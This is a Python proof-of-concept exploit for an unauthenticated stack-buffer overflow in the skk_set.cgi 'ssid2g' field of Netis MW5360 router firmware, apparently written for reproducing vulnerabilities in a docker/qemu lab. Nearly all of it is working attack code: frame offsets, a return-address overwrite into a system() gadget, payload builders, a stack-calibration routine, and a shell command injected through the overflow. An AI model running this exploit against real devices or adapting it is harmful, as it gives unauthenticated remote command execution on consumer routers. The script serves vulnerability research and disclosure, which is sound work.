#!/usr/bin/env python3
"""VULN-mw5360-70-rce-quickset-ssid2g — Netis Systems MW5360 V1.0.1.7563
unauthenticated skk_set.cgi quick_set=1 `ssid2g` stack-buffer overflow
(CWE-121) -> controlled $ra/$fp -> system() command execution (CWE-94).

Strengthens VULN-mw5360-07 (the crash-only DoS entry of the same decode
overflow, CVSS 7.5) to a working control-flow-hijack RCE: with the same
0x80 stack buffer, the decoded payload now sets a chosen saved $ra/$fp and
returns through the QuickAfter epilogue into a `jal system()` gadget.

Path (netis.cgi.mips, MIPS32-LE, base 0x400000, .dynsym symbols):

  POST /cgi-bin/skk_set.cgi   (flags=1 CGI entry; default MIB -> reachable
                               without any Cookie, login_flag=0)
    -> skk_set 0x419790 -> loop_set 0x4193b4 (CGI_SET_FUNC_MAP 0x43b2a0)
       entry 0: name="quick_set" w1=QuickStop 0x416880 w2=QuickAfter 0x416b34
                w3=0x427f6c ("/bin/script/bridge.sh")
    -> loop_set calls w1(params,"quick_set"); when it returns 0 it calls
       w2(params, w3) = QuickAfter(params, "/bin/script/bridge.sh")

  QuickAfter 0x416b34, frame 0xb8 (fp = sp after addiu):
    0x416bf4  get_form_value(params, "ssid2g")     -> $fp+0x24
    0x416c18  jal Base64decode                     $a0 = $fp+0x2c, $a1 = value
             (no length argument; writes decoded bytes + trailing NUL)
    0x416c38  jal strcpy                            $fp+0x2c -> pMib+0x62ca
    0x416c70  memset($fp+0x2c, 0, 0x80)
    0x416c94  apmib_get(0x159, $fp+0x2c)
    0x416d34  lw $t8, 0xbc($fp)   <-- 2nd arg (w3 0x427f6c) READ AGAIN here,
             passed to RunSystemCmd at 0x416d58 -> must survive in the payload
    0x416d6c  lw $ra, 0xb4($sp) ; 0x416d70 lw $fp, 0xb0($sp)
    0x416d74  addiu $sp, $sp, 0xb8 ; 0x416d78 jr $ra

  Frame geometry relative to B = $fp+0x2c (the decode buffer):
    B+0x00 .. B+0x7f   the 0x80-byte buffer
    B+0x84             saved $fp   $fp+0xb0
    B+0x88             saved $ra   $fp+0xb4
    B+0x90             QuickAfter's saved $a1 (w3 = 0x427f6c), read at 0x416d34
    B+0xa0             command string (below)
  A decoded payload of 0x100 (256) bytes reaches all of the above.
  After the epilogue $sp = old $fp + 0xb8 = B + 0x8c.

  Gadget used (inside netis.cgi .text):
    0x410238 addiu $t8,$fp,0xa0
    0x41023c move  $a0,$t8
    0x410240 jal   0x429ca0    ; system@plt
  Setting saved $fp = B makes $a0 = B+0xa0 = the command string we put at
  offset 0xa0 of the decoded payload.

Address calibration (qemu-mipsel-static 11.1.2 maps the guest stack at a
fixed address -- no ASLR in the guest -- but we still measure B in the same
request shape instead of hardcoding it):
  1. send a same-length calibration payload whose saved $ra = 0x416d78 (the
     `jr $ra` at QuickAfter's epilogue -> self loop) and saved $fp = 0x11111111;
     the CGI spins in the epilogue;
  2. from the lab container (`docker exec`) find the spinning skk_set.cgi
     /qemu-mipsel-static process, read /proc/<pid>/mem's 8 MiB guest stack
     mapping, and locate the 16-byte signature
         saved $fp (0x11111111) | saved $ra (0x416d78) | 0x41414141 | w3 (0x427f6c)
     at B+0x84 -> B;
  3. kill the spinner (and remove the /tmp/lock_all.lock left by the killed
     calibration CGI -- lab-only cleanup);
  4. send the exploit payload (same body length and header set, otherwise the
     CGI environment / stack layout shifts): saved $fp = B, saved $ra =
     0x410238, w3 slot = 0x427f6c, command at B+0xa0:
         echo <REPRO_NONCE> > /tmp/mw5360_v70_pwn; kill -9 $PPID
     and check the marker file contains exactly REPRO_NONCE.

Checks in this PoC (all must hold for PASS):
  1. baseline: GET /login.html -> 200;
  2. lab: container publishing the port is found; marker absent before;
  3. control: quick_set=1 & ssid2g=base64("abcdef") -> HTTP 200 ["SUCCESS"]
     and the marker file stays absent;
  4. calibration: a spinning skk_set.cgi process is found and its 8 MiB guest
     stack contains the signature -> B measured;
  5. exploit: same-length request with saved $fp=B / saved $ra=0x410238 runs
     system(cmd) -> marker file == REPRO_NONCE;
  6. after exploit: the exploited CGI is gone; boa still serves /login.html 200.

Usage:
    python3 poc/vuln-mw5360-70-rce-quickset-ssid2g.py --target http://127.0.0.1:56619
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-70-rce-quickset-ssid2g.py --target 127.0.0.1 --port 56619
"""
import argparse
import base64
import http.client
import os
import subprocess
import sys
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = ("/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState")
PWN_FILE = "/tmp/mw5360_v70_pwn"

PLEN = 0x100       # 256 decoded bytes: buffer + saved $fp/$ra + w3 slot + command
FP_SLOT = 0x84     # B + 0x84 = saved $fp
RA_SLOT = 0x88     # B + 0x88 = saved $ra
W3_SLOT = 0x90     # B + 0x90 = saved $a1 = 0x427f6c (w3, read at 0x416d34)
W3_VAL = 0x427F6C  # "/bin/script/bridge.sh"
CMD_OFF = 0xA0     # command string offset from B
GADGET = 0x410238  # addiu $t8,$fp,0xa0 ; move $a0,$t8 ; jal system@plt (0x429ca0)
LOOP = 0x416D78    # `jr $ra` at the QuickAfter epilogue: self-loop calibration
MARK = b"MARKERMARKERMARK"
# signature stored at B+0x84: saved $fp | saved $ra | 0x41414141 | w3 pointer
SIG = (b"\x11\x11\x11\x11" + b"\x78\x6d\x41\x00" +
       b"\x41\x41\x41\x41" + b"\x6c\x7f\x42\x00")
STACK_SPAN = 0x800000   # 8 MiB guest stack mapping under qemu-mipsel-static


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    """Return (status, body_text); never raises; no proxy; adds X-Repro-Nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: docker container that publishes `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if (":%d->" % port) in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=25)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def find_spinning_cgi(container):
    """PIDs of /qemu-mipsel-static ./skk_set.cgi processes (ours only)."""
    rc, out = dexe(container,
                   'for p in /proc/[0-9]*; do c=$(cat $p/cmdline 2>/dev/null | '
                   'tr "\\0" " "); case "$c" in *skk_set.cgi*) echo "$p $c";; esac; done')
    pids = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[1] == "/qemu-mipsel-static" and \
                parts[0].startswith("/proc/") and "skk_set.cgi" in line:
            pids.append(parts[0].split("/")[-1])
    return pids


def read_guest_stack(container, pid):
    """Read the 8 MiB guest stack mapping of `pid`; return (base, bytes)."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    base = None
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) == 5 and parts[1].startswith("rw") and "-" in parts[0]:
            a, b = parts[0].split("-")
            try:
                if int(b, 16) - int(a, 16) == STACK_SPAN:
                    base = int(a, 16)
                    break
            except ValueError:
                pass
    if base is None:
        return None, b""
    r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "dd",
                        "if=/proc/%s/mem" % pid, "bs=4096",
                        "skip=%d" % (base // 4096), "count=%d" % (STACK_SPAN // 4096)],
                       capture_output=True, timeout=40)
    return base, r.stdout or b""


def build_cal_payload():
    """Calibration: saved $ra = jr $ra (self loop), saved $fp = 0x11111111."""
    b = bytearray(b"A" * PLEN)
    b[0:len(MARK)] = MARK
    b[FP_SLOT:FP_SLOT + 4] = (0x11111111).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 4] = LOOP.to_bytes(4, "little")
    b[W3_SLOT:W3_SLOT + 4] = W3_VAL.to_bytes(4, "little")
    return bytes(b)


def build_exploit_payload(B, cmd):
    """Exploit: saved $fp = B (gadget a0 = B+0xa0), saved $ra = GADGET."""
    b = bytearray(b"A" * PLEN)
    c = cmd.encode()
    if len(c) >= PLEN - CMD_OFF:
        raise ValueError("command too long")
    b[CMD_OFF:CMD_OFF + len(c)] = c
    b[CMD_OFF + len(c)] = 0
    b[FP_SLOT:FP_SLOT + 4] = B.to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 4] = GADGET.to_bytes(4, "little")
    b[W3_SLOT:W3_SLOT + 4] = W3_VAL.to_bytes(4, "little")
    return bytes(b)


def form_body(payload):
    """POST body; identical length for calibration and exploit payloads."""
    return ("quick_set=1&ssid2g=" +
            urllib.parse.quote(base64.b64encode(payload).decode(), safe="")).encode()


def send_raw(host, port, body, nonce_val):
    """Fire the skk_set POST over http.client (blocking; call in a thread).

    Same header set as the calibration request: Content-Type + X-Repro-Nonce;
    http.client adds Host and Content-Length only.
    """
    def go():
        try:
            c = http.client.HTTPConnection(host, port, timeout=60)
            c.request("POST", SKKSET, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "X-Repro-Nonce": nonce_val})
            r = c.getresponse()
            print("[info] %s response: HTTP %s body=%r" % (
                SKKSET, r.status, r.read()[:120]))
        except Exception as e:
            print("[info] request ended: %s" % e)
    t = threading.Thread(target=go, daemon=True)
    t.start()
    return t


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    nonce_val = nonce()
    print("target=%s port=%d nonce=%s" % (host, port, nonce_val or "<none>"))

    checks = Checks()
    try:
        # 1 — baseline
        st, body = http_request(base + "/login.html")
        checks.add("baseline: GET /login.html -> 200", st == 200, "HTTP %s" % st)

        # unauth context (default MIB: login_flag=0, no Cookie is sent anywhere)
        st, body = http_request(base + STATE_QUERY)
        lf = "?"
        try:
            import re as _re
            m = _re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
            lf = m.group(1) if m else "?"
        except Exception:
            pass
        checks.add("unauthenticated context: skk_get routerState login_flag=0 "
                   "(no Cookie sent)", st == 200 and lf == "0",
                   "HTTP %s login_flag=%s" % (st, lf))

        # 2 — lab container + clean marker
        cont, msg = find_container(port)
        checks.add("lab: container publishing the port is found", cont is not None,
                   "%s (%s)" % (cont, msg))
        if cont is None:
            finish("UNVERIFIED", "cannot find the lab container for port %d -- this PoC "
                   "needs the docker exec observation channel to read the guest stack" % port)
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        existed = "EXIST" in out
        checks.add("baseline: marker file %s absent before the trigger" % PWN_FILE,
                   not existed, "probe=%r" % out[-80:])

        # 3 — control: short ssid2g behaves normally
        ctl = base64.b64encode(b"abcdef").decode()
        st, body = http_request(
            base + SKKSET, method="POST",
            data=urllib.parse.urlencode({"quick_set": "1", "ssid2g": ctl}).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add('control: POST skk_set.cgi quick_set=1&ssid2g=base64("abcdef") '
                   '-> 200 ["SUCCESS"]', st == 200 and '"SUCCESS"' in body,
                   "HTTP %s body=%r" % (st, body[:80]))
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("control: short ssid2g leaves the marker file absent",
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 4 — calibration request (same body length + same header set as the exploit)
        cmd = "echo %s > %s; kill -9 $PPID" % (nonce_val, PWN_FILE)
        cal = build_cal_payload()
        exp_len = len(form_body(build_exploit_payload(0, cmd)))
        if len(form_body(cal)) != exp_len:
            finish("FAIL", "calibration body length %d != exploit %d" %
                   (len(form_body(cal)), exp_len))
        print("[info] body length=%d (calibration == exploit)" % exp_len)

        send_raw(host, port, form_body(cal), nonce_val)

        B = None
        hung_pid = None
        deadline = time.time() + 15.0
        while time.time() < deadline and B is None:
            for pid in find_spinning_cgi(cont):
                sbase, dump = read_guest_stack(cont, pid)
                if not dump:
                    continue
                idx = dump.find(SIG)
                if idx >= 0:
                    B = sbase + idx - FP_SLOT
                    hung_pid = pid
                    break
            if B is None:
                time.sleep(0.15)
        checks.add("calibration: spinning skk_set.cgi stack contains the signature; "
                   "B measured", B is not None,
                   ("B=0x%x pid=%s" % (B, hung_pid)) if B is not None else
                   "no signature in stack")
        if hung_pid is not None:
            dexe(cont, "kill -9 %s 2>/dev/null; true" % hung_pid)
        if B is None:
            finish("FAIL", "calibration failed: no spinning skk_set.cgi stack with the signature")

        # lab-only cleanup: the killed calibration CGI leaves /tmp/lock_all.lock,
        # which would make the next skk_set.cgi request return ["LOCK"].
        dexe(cont, "rm -f /tmp/lock_all.lock; true")

        # 5 — exploit request
        exp = build_exploit_payload(B, cmd)
        body_exp = form_body(exp)
        if len(body_exp) != len(form_body(cal)):
            finish("FAIL", "body length mismatch: exploit=%d calibration=%d" %
                   (len(body_exp), len(form_body(cal))))
        print("[info] exploit body length=%d" % len(body_exp))
        send_raw(host, port, body_exp, nonce_val)

        got = ""
        deadline = time.time() + 10.0
        while time.time() < deadline:
            rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
            if "RC=0" in out:
                got = out.split("RC=")[0].strip()
                break
            time.sleep(0.15)
        checks.add("exploit: controlled $ra -> gadget jal system -> marker file written",
                   got == nonce_val, "marker=%r expected=%r" % (got[:80], nonce_val))

        # 6 — CGI ended (killed via $PPID); boa still serving
        left = find_spinning_cgi(cont)
        checks.add("exploit: exploited skk_set.cgi process is gone (killed via $PPID)",
                   len(left) == 0, "remaining=%r" % (left,))
        st, _ = http_request(base + "/login.html")
        checks.add("after exploit: boa still serving /login.html -> 200", st == 200,
                   "HTTP %s" % st)

        if not checks.all_ok:
            bad = [i["name"] for i in checks.items if not i["ok"]]
            finish("FAIL", "failed checks: %s" % "; ".join(bad)[:300])

        finish("PASS",
               "unauthenticated POST skk_set.cgi quick_set=1 ssid2g=base64(256B) overflowed "
               "QuickAfter()'s 0x80 stack buffer at $fp+0x2c; saved $ra/$fp overwritten "
               "($ra=0x410238 gadget: addiu t8,fp,0xa0; move a0,t8; jal system@0x429ca0), "
               "saved $fp=B -> a0=B+0xa0 ran the command in the decoded payload; "
               "%s == REPRO_NONCE (B=0x%x)" % (PWN_FILE, B))
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        finish("FAIL", "exception: %s" % traceback.format_exc(limit=1).replace("\n", " ")[:200])


if __name__ == "__main__":
    main()
